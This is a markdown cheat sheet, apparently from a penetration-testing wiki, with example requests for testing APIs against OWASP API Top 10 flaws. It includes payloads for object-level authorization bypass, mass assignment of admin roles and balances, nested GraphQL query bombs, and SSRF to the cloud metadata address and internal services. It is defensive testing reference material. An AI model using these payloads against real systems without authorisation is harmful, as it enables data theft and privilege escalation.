---
title: "API Security Cheat Sheet: Authorization and Endpoint Testing"
description: >-
  API security testing examples for object and function authorization, mass assignment, data exposure, resource limits, SSRF and undocumented endpoints.
icon: circle-nodes
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# API Security

## API Security — Cheat Sheet

{% hint style="info" %}
**What is API Security?**

API security depends on enforcing identity, authorization, and business rules for every operation and field. A documented interface is not a security boundary: alternate versions, bulk handlers, and hidden properties can reach the same underlying data.
{% endhint %}

<details open>

<summary>BOLA/IDOR (API1)</summary>

{% code title="Broken Object Level Authorization" overflow="wrap" %}
```http
GET /api/v1/users/2 HTTP/1.1
```
{% endcode %}

{% code title="Access admin account — ID=1 is often admin" overflow="wrap" %}
```http
GET /api/v1/users/1 HTTP/1.1
```
{% endcode %}

{% code title="Send message as another user" overflow="wrap" %}
```text
POST /api/v1/messages
{"to": "other_user_id"}
```
{% endcode %}

{% code title="Modify another account&#x27;s settings" overflow="wrap" %}
```text
PUT /api/v1/accounts/other_id/settings
```
{% endcode %}

{% code title="Modify another user&#x27;s order (as unauthorized user)" overflow="wrap" %}
```text
PATCH /api/v1/orders/ORDER_ID
```
{% endcode %}

</details>

<details open>

<summary>BOPLA/Mass Assignment (API3)</summary>

{% code title="Mass assignment: add admin field to registration" overflow="wrap" %}
```text
POST /api/register
{"username":"x","password":"y","isAdmin":true}
```
{% endcode %}

{% code title="Privilege escalation via mass assignment" overflow="wrap" %}
```text
PATCH /api/users/me
{"role":"admin"}
```
{% endcode %}

{% code title="Modify protected fields via mass assignment" overflow="wrap" %}
```text
PUT /api/profile
{"email":"x@y.com","balance":999999}
```
{% endcode %}

</details>

<details open>

<summary>Broken Function Level Auth (API5)</summary>

{% code title="BFLA" overflow="wrap" %}
```text
DELETE /api/v1/admin/users/123
```
{% endcode %}

{% code title="Admin endpoint accessed with regular session" overflow="wrap" %}
```text
GET /api/v1/admin/reports
```
{% endcode %}

{% code title="Role modification endpoint accessible to regular users" overflow="wrap" %}
```text
PUT /api/v1/users/123/role
```
{% endcode %}

</details>

<details open>

<summary>Excessive Data Exposure (API6)</summary>

{% code title="Compare response to what the UI shows — look for extra fields: password_hash, internal_id, credit_card_last4" overflow="wrap" %}
```text
GET /api/users/me
```
{% endcode %}

{% code title="Hidden fields in API responses — server sends more than it should" overflow="wrap" %}
```text
Inspect all API responses for fields not rendered in the UI — filter logic may hide data client-side only
```
{% endcode %}

</details>

<details open>

<summary>Rate Limiting / Resource Consumption (API4)</summary>

{% code title="Send array of 1000+ queries" overflow="wrap" %}
```json
[{"query":"..."},{"query":"..."}]
```
{% endcode %}

{% code title="Nested resource bomb — deeply recursive GraphQL query" overflow="wrap" %}
```text
query { user { posts { comments { likes { user { posts { ... } } } } } } }
```
{% endcode %}

{% code title="Large file upload without size limits causes resource exhaustion" overflow="wrap" %}
```text
Upload endpoint with no Content-Length check
```
{% endcode %}

</details>

<details open>

<summary>SSRF via API (API7)</summary>

{% code title="Cloud SSRF via API fetch endpoint" overflow="wrap" %}
```text
POST /api/fetch
{"url":"http://169.254.169.254/latest/meta-data/"}
```
{% endcode %}

{% code title="Webhook SSRF to internal services" overflow="wrap" %}
```text
POST /api/webhook
{"callback":"http://internal-api/admin"}
```
{% endcode %}

</details>

<details open>

<summary>Security Misconfiguration (API8)</summary>

{% code title="Exposed Swagger/OpenAPI docs — full endpoint listing" overflow="wrap" %}
```text
/api/swagger.json
```
{% endcode %}

{% code title="OpenAPI specification exposed publicly" overflow="wrap" %}
```text
/api/openapi.json
```
{% endcode %}

{% code title="GraphQL with introspection enabled — full schema disclosure" overflow="wrap" %}
```text
/api/graphql
```
{% endcode %}

{% code title="Check exposed HTTP methods and CORS headers" overflow="wrap" %}
```text
OPTIONS /api/users
```
{% endcode %}

</details>

<details open>

<summary>Shadow APIs (API9)</summary>

{% code title="Try versioned shadow endpoints: /api/v2/, /api/v3/, /api-old/, /api-beta/, /api/internal/" overflow="wrap" %}
```text
/api/v2/
```
{% endcode %}

{% code title="JS source mining for hidden API endpoints" overflow="wrap" %}
```text
Search JS bundle files for fetch() and axios() calls to find undocumented endpoint paths
```
{% endcode %}

{% code title="Mobile app endpoints may expose additional or unprotected API surface" overflow="wrap" %}
```text
Intercept mobile app traffic — mobile APIs often differ from web app endpoints
```
{% endcode %}

</details>
